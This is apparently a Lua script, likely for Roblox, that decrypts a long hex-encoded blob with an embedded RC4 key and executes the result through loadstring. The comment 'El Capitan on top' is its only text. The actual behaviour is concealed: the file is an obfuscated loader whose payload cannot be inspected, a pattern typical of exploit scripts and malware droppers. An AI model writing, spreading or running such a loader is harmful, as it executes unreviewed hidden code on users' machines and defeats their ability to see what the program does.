--[[ ⚓ El Capitan on top ]]
local k="5fa3fe1c3d16855e10d1d2020fb0735b4e555d38f3a26ffddd7165a25ae4321e"
local d="a5e116f72290036489cc53e9435b57da6db19929b0923810c3ba02a614bcf78d81ece2e49eabd7c9c045d9241051360733b2889ca8660f120dc18f79a9041a6fc3c5cb88159ccae4e4be5213e7af195f96b957b8442c28c9f5d65cdf77e6e4fd046fb7705d6d7f56de35fd431822f36ff4e676e15117b92e76c3b556136322901dcd76dc739f8dc06fbfc8ae183833754af57b5a1d29a3ac31676156bb8e7c57b220205bca953831279ecbf96f77d9aaf39cdfe405a298288e725ebc8fc08dce08ac1c0b6a140ef72d241cca01f7366d29a56e2afb348a546dd75eabe5ad2267c002007fa7f034795c58fb979414ad7f5edbd371f5e0d9d58c9855bc936272e7ed78bfa2467cd3d76ba26f389739310e967a4a72b4bf5c41fe795b3004b048118cd41e635a2b5c5c8286301fd819a659edba6a86b493"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
